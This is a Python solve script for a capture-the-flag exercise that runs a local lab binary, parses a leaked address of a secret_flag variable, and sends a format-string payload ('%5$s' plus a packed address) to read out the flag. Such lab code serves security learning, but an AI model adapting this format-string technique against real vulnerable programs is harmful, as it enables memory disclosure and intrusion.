#!/usr/bin/env python3
"""solve_binary1.py — Printf Pandora format-string exploit."""
import subprocess, struct, re, os, sys, time

BINARY = os.path.expanduser("~/Desktop/ctf/c_programs/format_string")

def main():
    if not os.path.exists(BINARY):
        print(f"[!] Binary not found: {BINARY}")
        sys.exit(1)

    print(f"[*] Spawning {BINARY}")
    p = subprocess.Popen([BINARY],
                         stdin=subprocess.PIPE,
                         stdout=subprocess.PIPE,
                         bufsize=0)

    out = b""
    while b"Enter your name:" not in out:
        b = p.stdout.read(1)
        if not b:
            print("[!] Binary exited unexpectedly")
            sys.exit(1)
        out += b

    print("--- Startup output ---")
    print(out.decode("latin-1", errors="replace"))

    m = re.search(rb"secret_flag is at: (0x[0-9a-fA-F]+)", out)
    if not m:
        print("[!] Could not parse leaked address")
        p.kill(); sys.exit(1)
    addr = int(m.group(1), 16)
    print(f"[+] Leaked secret_flag address: {hex(addr)}")

    payload = b"%5$s" + b" " * 12 + struct.pack("<Q", addr) + b"\n"
    print(f"[+] Payload ({len(payload)} bytes): {payload!r}")

    p.stdin.write(payload)
    p.stdin.flush()

    time.sleep(0.2)
    resp = p.stdout.read()
    print("--- Response ---")
    print(resp.decode("latin-1", errors="replace"))

    flag_match = re.search(rb"(CTF\{[^}]+\})", resp)
    if flag_match:
        flag = flag_match.group(1).decode()
        print(f"\n[+] FLAG CAPTURED: {flag}")
    else:
        print("\n[!] No flag in output — alignment may be off")

    p.wait()

if __name__ == "__main__":
    main()
